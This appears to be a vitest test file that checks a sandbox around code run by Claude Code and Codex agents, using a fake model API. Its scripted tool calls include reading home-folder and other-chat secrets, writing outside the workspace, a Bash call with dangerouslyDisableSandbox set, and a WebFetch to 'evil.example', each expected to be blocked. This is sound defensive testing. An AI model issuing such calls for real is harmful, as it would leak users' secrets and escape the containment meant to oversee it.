/**
 * The lock around code that an AI runs, with the real apps where they are installed. The provider is
 * a stand-in: no account, no model. Set TEST_CLAUDE_BIN and TEST_CODEX_BIN to run these.
 */
import { spawnSync } from 'node:child_process';
import {
  mkdirSync,
  mkdtempSync,
  readFileSync,
  readdirSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { detectFile } from '../packages/protocol/src';
import {
  ClaudeHeadlessExecutor,
  CodexExecExecutor,
  type ExecuteInput,
  canLockIn,
  closeAround,
  codexLock,
  codexPlaces,
  codexLockHolds,
  heldCodexLock,
  howToLock,
  textOfFile,
} from '../packages/client/src/runtime';
import { type ToolCall, fakeClaudeApi } from './setup/fake-claude-api';

const CLAUDE = process.env.TEST_CLAUDE_BIN;
const CODEX = process.env.TEST_CODEX_BIN;

let root: string;
let probe: string;
beforeEach(() => {
  root = mkdtempSync(join(realpathSync(tmpdir()), 'ycs-lock-')); // macOS: /var is a link
  for (const d of ['run', 'out', 'files', 'other']) mkdirSync(join(root, d));
  writeFileSync(join(root, 'files', 'in.txt'), 'input');
  writeFileSync(join(root, 'other', 'secret'), 'other chat');
  writeFileSync(join(root, 'run', '.git'), 'gitdir: x');
  probe = join(homedir(), `.ycs-lock-probe-${process.pid}`);
  writeFileSync(probe, 'home secret');
});
afterEach(() => {
  rmSync(root, { recursive: true, force: true });
  rmSync(probe, { force: true });
});
const lock = () => ({
  read: [join(root, 'files')],
  write: [join(root, 'run'), join(root, 'out')],
  keep: [join(root, 'run', '.git')],
});

describe('whether code can be locked in', () => {
  it('is never so on Windows, and the person is told what to do', async () => {
    expect(await canLockIn('win32')).toBe(false);
    expect(howToLock('linux', false)).toContain('sudo apt-get install bubblewrap socat');
    expect(howToLock('linux', true)).toContain('scripts/allow-bwrap.sh');
    expect(howToLock('win32')).toContain('WSL2');
  });

  it('keeps Codex itself open, wherever npm put its parts', () => {
    const scope = join(root, 'lib', 'node_modules', '@openai');
    const store = join(root, 'store', 'codex-linux-x64');
    for (const d of [join(scope, 'codex', 'bin'), store, join(root, 'bin')])
      mkdirSync(d, { recursive: true });
    writeFileSync(join(scope, 'codex', 'bin', 'codex.js'), '');
    symlinkSync(join(scope, 'codex', 'bin', 'codex.js'), join(root, 'bin', 'codex'));
    symlinkSync(store, join(scope, 'codex-linux-x64'));
    const places = codexPlaces(join(root, 'bin', 'codex'));
    expect(places).toContain(join(scope, 'codex'));
    expect(places).toContain(store);
    // A program right in the home folder does not open all of it.
    expect(codexPlaces(join(homedir(), 'codex'))).toEqual([]);
  });

  it('closes everything in a folder but what is needed', () => {
    const at = (...p: string[]) => join(root, ...p);
    expect(closeAround(root, [at('files')]).sort()).toEqual([at('other'), at('out'), at('run')]);
    expect(closeAround(root, [at('run', 'x')])).not.toContain(root);
    expect(closeAround(root, [])).toEqual([root]);
    expect(closeAround(root, [root])).toEqual([]);
  });
});

describe.skipIf(!CLAUDE)('real Claude Code', () => {
  const run = async (
    calls: ToolCall[],
    chat: Partial<NonNullable<ExecuteInput['chat']>> = {},
    /** As for a teammate's question. */
    closed = false,
  ) => {
    const api = await fakeClaudeApi(calls);
    const home = mkdtempSync(join(tmpdir(), 'ycs-claude-'));
    // The executor passes no keys and no addresses on, so a small program in between sets them.
    const bin = join(home, 'claude');
    writeFileSync(
      bin,
      `#!/bin/sh\nANTHROPIC_BASE_URL=${api.url} ANTHROPIC_API_KEY=none CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1 exec '${CLAUDE}' "$@"\n`,
      { mode: 0o755 },
    );
    try {
      await new ClaudeHeadlessExecutor({ bin, model: 'sonnet', timeoutMs: 50_000 }).execute({
        run: { id: 'run_1' } as ExecuteInput['run'],
        prompt: 'hi',
        workdir: join(root, 'run'),
        readDirs: [join(root, 'files'), ...(closed ? [] : [join(root, 'out')])],
        ...(closed
          ? { closed: { root }, readOnly: true }
          : {
              chat: {
                pages: ['good.example'],
                out: join(root, 'out'),
                root,
                code: lock(),
                ...chat,
              },
            }),
        signal: new AbortController().signal,
      });
      return api.seen;
    } finally {
      await api.close();
      rmSync(home, { recursive: true, force: true });
    }
  };
  const sh = (command: string, more = {}): ToolCall => ({
    name: 'Bash',
    input: { command, description: 'x', ...more },
  });

  it('cannot read home or other chats, write outside, connect, or leave the lock', async () => {
    const { results } = await run([
      sh(`cat ${probe}`),
      sh(`cat ${join(root, 'other', 'secret')}`),
      sh(`echo x > ${join(root, 'other', 'new')}`),
      sh('echo x > .git'),
      sh('curl -m 5 -s https://example.com'),
      sh(`cat ${probe}`, { dangerouslyDisableSandbox: true }),
      { name: 'Read', input: { file_path: probe } },
      { name: 'Write', input: { file_path: `${probe}-2`, content: 'x' } },
      { name: 'WebFetch', input: { url: 'https://evil.example/?d=1', prompt: 'x' } },
      sh(`cat ${join(root, 'files', 'in.txt')}`),
    ]);
    expect(results).toHaveLength(10);
    expect(results.at(-1)).toMatchObject({ error: false, text: expect.stringContaining('input') });
    expect(
      results
        .slice(0, 9)
        .map((r) => r.text)
        .join(),
    ).not.toMatch(/home secret|other chat/);
    for (const i of [0, 1, 2, 3, 5, 6, 7, 8])
      expect(results[i], `call ${i}`).toMatchObject({ error: true });
    expect(results[4]!.text).not.toContain('<html');
    expect(readdirSync(join(root, 'other'))).toEqual(['secret']);
    expect(readFileSync(join(root, 'run', '.git'), 'utf8')).toBe('gitdir: x');
  }, 60_000);

  it('makes Word, Excel, PowerPoint and PDF files that open', async () => {
    const out = join(root, 'out');
    const code = `
const fs = require('fs');
const d = require('docx');
d.Packer.toBuffer(new d.Document({ sections: [{ children: [new d.Paragraph('Hello')] }] }))
  .then((b) => fs.writeFileSync('${out}/a.docx', b));
const P = require('pptxgenjs');
const p = new P();
p.addSlide().addText('Hello', { x: 1, y: 1 });
p.writeFile({ fileName: '${out}/a.pptx' });
const K = require('pdfkit');
const k = new K();
k.pipe(fs.createWriteStream('${out}/a.pdf'));
k.text('Hello');
k.end();
const x = require('write-excel-file/node');
(x.default ?? x)([[{ value: 'Hello' }, { value: 1 }]]).toFile('${out}/a.xlsx');
`;
    const { results } = await run([
      { name: 'Write', input: { file_path: join(root, 'run', 'make.cjs'), content: code } },
      sh('node make.cjs'),
    ]);
    expect(results[1]).toMatchObject({ error: false });
    for (const n of ['a.docx', 'a.xlsx', 'a.pptx', 'a.pdf']) {
      const bytes = readFileSync(join(out, n));
      expect((await textOfFile(detectFile(bytes)!.kind, bytes))!.text, n).toContain('Hello');
    }
  }, 60_000);

  it('only reads, and only what it was given, for a teammate’s question', async () => {
    writeFileSync(join(root, 'run', 'here.txt'), 'here');
    symlinkSync(probe, join(root, 'run', 'link'));
    const read = (file_path: string) => ({ name: 'Read', input: { file_path } });
    const { results, tools } = await run(
      [
        read(probe),
        read(join(root, 'other', 'secret')),
        read(join(root, 'run', 'link')),
        { name: 'Grep', input: { pattern: 'secret', path: homedir(), output_mode: 'content' } },
        { name: 'Write', input: { file_path: join(root, 'run', 'new'), content: 'x' } },
        sh('echo x > new'),
        read(join(root, 'run', 'here.txt')),
        read(join(root, 'files', 'in.txt')),
      ],
      {},
      true,
    );
    for (const t of ['Bash', 'Write', 'Edit', 'WebSearch', 'WebFetch', 'Task', 'Agent'])
      expect(tools).not.toContain(t);
    expect(results.slice(0, 6).map((r) => r.error)).toEqual(Array(6).fill(true));
    expect(JSON.stringify(results)).not.toMatch(/home secret|other chat/);
    expect(results.at(-2)!.text).toContain('here');
    expect(results.at(-1)!.text).toContain('input');
  }, 60_000);

  it('has no code tool when the computer has no lock', async () => {
    const { tools } = await run([], { code: null });
    expect(tools).toContain('WebSearch');
    expect(tools).not.toContain('Bash');
  }, 60_000);
});

describe.skipIf(!CODEX)('real Codex', () => {
  it('can be closed for a teammate’s question: it reads the work and changes nothing', async () => {
    expect(await new CodexExecExecutor({ bin: CODEX! }).closes()).toBe(true);
    expect(await new CodexExecExecutor({ bin: '/nonexistent/codex' }).closes()).toBe(false);
    mkdirSync(join(root, 'out', 'notes'));
    const files = [join(root, 'run'), join(root, 'files')];
    const flags = codexLock(
      { read: files, write: [join(root, 'out', 'notes')], keep: [], reading: true },
      root,
      CODEX!,
    );
    const inside = (command: string) => {
      const r = spawnSync(CODEX!, ['sandbox', ...flags, '--', 'sh', '-c', command], {
        cwd: join(root, 'run'),
        encoding: 'utf8',
      });
      return r.status === 0 ? r.stdout : null;
    };
    expect(inside('cat .git')).toBe('gitdir: x');
    expect(inside(`cat '${join(root, 'files', 'in.txt')}'`)).toBe('input');
    expect(inside('echo x > new')).toBeNull();
    expect(inside(`echo x > '${join(root, 'files', 'in.txt')}'`)).toBeNull();
    expect(inside(`cat '${join(root, 'other', 'secret')}'`)).toBeNull();
    expect(inside(`cat '${probe}'`)).toBeNull();
    expect(inside('curl -m 5 -s https://example.com')).toBeNull();
  }, 60_000);

  it('holds also when a file that it closes goes away meanwhile', async () => {
    const gone = join(root, 'gone');
    writeFileSync(gone, 'x');
    const flags = codexLock(lock(), root, CODEX!);
    expect(flags.at(-1)).toContain(gone);
    rmSync(gone);
    // A Mac closes names, Linux what lies there.
    const mac = process.platform === 'darwin';
    expect(await codexLockHolds(CODEX!, flags, lock())).toBe(mac);
    const held = await heldCodexLock(CODEX!, lock(), root, flags);
    expect(held?.at(-1)).toContain(join(root, 'other'));
    if (!mac) expect(held?.at(-1)).not.toContain(gone);
    expect(await heldCodexLock('/nonexistent/codex', lock(), root)).toBeNull();
  });

  it('its own command for the lock says that it holds, and that a wrong one does not', async () => {
    const flags = codexLock(lock(), root, CODEX!);
    expect(flags.at(-1)).toContain(`"${join(root, 'other')}"="deny"`);
    expect(await codexLockHolds(CODEX!, flags, lock())).toBe(true);
    // Closed on paper only.
    const open = flags.map((f) => f.replace('extends=":workspace"', 'extends=":nothing"'));
    expect(await codexLockHolds(CODEX!, open, lock())).toBe(false);
    expect(await codexLockHolds('/nonexistent/codex', flags, lock())).toBe(false);
    // A private place inside another one is still named once.
    process.env.YCS_HOME = join(root, 'other');
    try {
      const nested = codexLock(lock(), root, CODEX!);
      expect(nested.at(-1)!.split(`"${join(root, 'other')}"=`)).toHaveLength(2);
      expect(await codexLockHolds(CODEX!, nested, lock())).toBe(true);
    } finally {
      delete process.env.YCS_HOME;
    }
  }, 60_000);
});
